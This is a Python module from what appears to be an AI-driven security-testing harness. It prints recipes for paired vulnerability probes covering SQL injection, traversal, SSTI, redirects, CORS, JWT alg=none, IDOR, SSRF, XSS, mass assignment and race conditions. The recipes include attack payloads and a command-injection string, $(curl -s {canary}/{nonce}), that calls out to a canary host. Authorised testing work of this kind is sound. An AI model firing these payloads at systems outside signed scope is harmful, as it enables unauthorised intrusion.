"""Probe pairs, on demand. Kept out of the system prompt on purpose: always-on prose is what
makes a harness expensive and a model rigid. `hx recipe` prints this, `hx surface plan` inlines
the one line that matters for the entry in front of you."""

RECIPES = """Probe recipes - the same request twice, differing only in the attack. A lead that never
becomes a paired probe never becomes a verdict; this is the step most hunters skip.

  http.diff (grade B): a generic stable difference between {value} and benign. This is a signal, not a
    vulnerability proof; use http.classproof when the class is one of the eight below.

  http.classproof (grade A only when the class predicate and every control pass):
    class=sqli       value="alice' AND '1'='1'" benign="alice' AND '1'='2'" baseline="zzz' AND '1'='1'" marker=alice
                     (the final predicate quote matters; marker is the expected row returned only by the true arm;
                     raw spaces/quotes are URL-encoded automatically)
    class=traversal  value=../secret, benign=../missing, baseline=public-file, marker=sealed outside-root content
    class=ssti       value={{7*7}}, benign={{7*8}}, expect=49, benign_expect=56 (raw expressions are URL-encoded automatically)
    class=redirect   value=https://evil/a, baseline=https://evil/b, benign=/local; redirects are never followed
                     destinations must differ from the target origin
    class=cors       marker=a field/value present in the response body (not a header name), headers_test/headers_control
                     carry two distinct Origins; exact ACAO + credentials required
    class=host       marker=a path/token present in both links (for reset links /reset?token=), not the attacker host;
                     headers_test/headers_control carry two Hosts; the Host must control the link
    class=cache      marker=the injected host value (for example hx.invalid), headers_test primes the cache
                     (X-Forwarded-Host or Host); a fresh clean control and victim read are automatic
    class=jwt        marker=response-body field, headers_test=Bearer alg=none JWT, headers_control=Bearer junk,
                     expect_alg=none; anonymous control is automatic

  idor.differential (grade A): two real identities; the victim's sealed nonce must come back to the
    attacker, and own, owner, anonymous and missing-object controls must agree. URL mode uses
    path_other/path_own and expects a 404 missing control. Body mode uses body_other/body_own/
    body_missing (JSON objects or strings), defaults to POST + application/json, and accepts an
    explicit 404 or GraphQL data-null missing response. Body mode requires identity_b or headers_b
    for the owner control. Set a precise nonce_path (for example data.profile.nonce); the finding
    key derives from the endpoint and full nonce parent path, not a free-text operation label.
    Alias, batch, and truncated responses are ambiguous and are never guessed.

  ssrf.oob (grade B): {canary}/{nonce} in the parameter, and the same endpoint WITHOUT it passed as
    control_url so the silence is attributable. A hit carrying our own User-Agent is inconclusive.

  oob.inject (grade A with control): kind=cmd puts $(curl -s {canary}/{nonce}) or a backtick
    substitution in {payload}; kind=xxe sends a DOCTYPE SYSTEM entity as raw XML. Put {payload} in
    url_template (URL-encoded automatically) or body. The automatic inert control carries a bare
    canary URL (XML text for xxe), so URL detonators fire it; control=false downgrades to grade B.
    Reflection, harness-UA hits, or a firing control are inconclusive. HTTP only: DNS exfiltration is
    not covered. A loopback canary needs a same-host target; off-host silence is unprovable, not refuted.
    Custom payload_template must retain both placeholders.

  xss.execute (grade A): post the {nonce} payload, then read the page in a browser. Reflection is
    not execution. A payload without {nonce} raises an error - that is not a refutation. Optional
    login_url (with {next}) + identity_marker + identity_a/headers_a requires execution in the sealed
    private DOM; anonymous HTTP and fresh-profile browser controls are automatic.

  browser.identity (grade A): kind=cors or csrf, with base/path as the target and login_url containing
    {next}. The second-origin attack_url needs {target}, {nonce}, {marker}, {identity}; csrf also needs
    {value} and {field}. identity_path defaults to /identity-js, an independent session-proof script.
    CORS requires the private marker in the runtime result element. CSRF uses read_path/value_path for
    before/after state and a fresh value_template. Anonymous browser controls are automatic. Every
    origin must be in signed scope; public markers and no-effect writes never become findings.

  Enumerate the WRITES as carefully as the reads. `hx surface writes` lists every non-GET endpoint
    the crawl found, with the fields its form carries; `hx surface ls` shows the reads. Logic,
    mass-assignment and privilege bugs live on the write side. The mechanical test (OWASP API3):
    take a field the app RETURNS to you - `role`, `price`, `credit`, `verified` - and add it to a
    write that does not ask for it. `state.delta` then decides whether it was accepted.

  state.delta (grade A): for bugs nobody wrote a page for - mass assignment, privilege escalation,
    price or quantity tampering, approval bypass. Point read_url at state you can re-read (`/me`),
    act_url at the write, and name the smuggled `field`. Put only normal fields in act_body; the
    oracle injects the smuggled field, and a field already in act_body is a PARAM ERROR. The oracle
    sends the same write WITHOUT that field as the control arm; if both arms move the field, the
    verdict is inconclusive, not proven, because the change is not attributable to what you smuggled.

  race.limit (grade A, positive only): base/path/read_path contain {race} for a fresh one-redemption
    resource. Each attempt jointly dispatches two requests, then sends two sequential controls and two
    read-backs (six requests). Proven requires exact 200/200 responses, count=2 with both distinct fresh
    tokens persisted, and a sequential 200/409 control preserving count=1. Sequential or invariant-held
    runs are inconclusive: this oracle NEVER refutes, because finite black-box runs cannot prove race
    absence. mode=sequential is a decoy, not a race. mode_param is OFF by default; when set, it is part
    of the tested configuration and can confound attribution. Requests use killable subprocesses, one
    total deadline, a shared dispatch time and one User-Agent across all six. Transport errors, duplicate
    tokens and invalid controls are never guessed."""


def render(only: str = "") -> str:
    if not only:
        return RECIPES
    needle = only.lower()
    lines = RECIPES.splitlines()
    keep = [ln for ln in lines if needle in ln.lower()]
    return "\n".join(keep) if keep else f"no recipe mentions {only!r}\n\n" + RECIPES
